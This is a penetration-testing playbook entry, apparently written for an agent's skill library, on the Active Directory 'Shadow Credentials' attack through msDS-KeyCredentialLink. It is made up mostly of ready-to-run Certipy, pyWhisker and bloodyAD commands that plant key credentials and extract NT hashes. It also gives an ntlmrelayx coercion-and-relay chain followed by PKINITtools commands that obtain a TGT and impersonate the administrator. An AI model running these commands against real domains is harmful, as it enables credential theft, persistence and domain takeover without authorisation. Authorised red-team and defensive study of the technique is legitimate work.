# ADCS — Shadow Credentials (msDS-KeyCredentialLink)

### Shadow Credentials

Write access to a target's `msDS-KeyCredentialLink` attribute lets an
attacker add an attacker-controlled public key as if the account had
enrolled a new Windows Hello for Business device, then authenticate as
that account via Kerberos PKINIT using the matching private key — no
password/hash needed. Requires DC ≥ Server 2016 and AD CS/PKINIT
configured. Computer objects can write their own `msDS-KeyCredentialLink`
(self-abuse primitive); user objects generally cannot.

```bash
# Certipy — full auto (add cred, PKINIT, extract NT hash)
/opt/tools/Certipy/venv/bin/certipy shadow -account user -dc-ip 10.10.10.10 -dns-tcp -ns 10.10.10.10 -k -no-pass -target dc.domain.lab auto

# pyWhisker
pywhisker -d domain.local -u user1 -p complexpassword --target user2 --action add

# bloodyAD
bloodyAD --host 10.10.10.10 -u username -p 'P@ssw0rd' -d domain.lab add shadowCredentials targetpc$
```

Combine with NTLM relay for zero-credential compromise: coerce (PetitPotam/printerbug), relay to
LDAP(S), `ntlmrelayx.py --shadow-credentials` writes the Shadow Credential on the relayed
identity's own object — then PKINIT for a TGT, S4U2Self for service tickets:

```bash
ntlmrelayx.py -t ldaps://dc02 --shadow-credentials --shadow-target 'dc01$' <SMB_RECEIVER>   # SMB-coerced: receiver per § Listener Ports of skill_ref('ad-methodology', 'relay-lateral-movement')
/opt/tools/PKINITtools/venv/bin/python3 /opt/tools/PKINITtools/gettgtpkinit.py domain.lab/target\$ target.ccache -cert-pfx target.pfx -pfx-pass <pass>
/opt/tools/PKINITtools/venv/bin/python3 /opt/tools/PKINITtools/gets4uticket.py kerberos+ccache://domain.lab\\target\$:target.ccache@dc.domain.lab \
  cifs/target.domain.lab@domain.lab administrator@domain.lab administrator_target.ccache
```

## Related: Shadow Credentials as Persistence (pointer)

A Key Credential in a target's `msDS-KeyCredentialLink` is separate credential material that
survives a password reset on the target account — flag it in remediation. Full technique:
§ Shadow Credentials above.
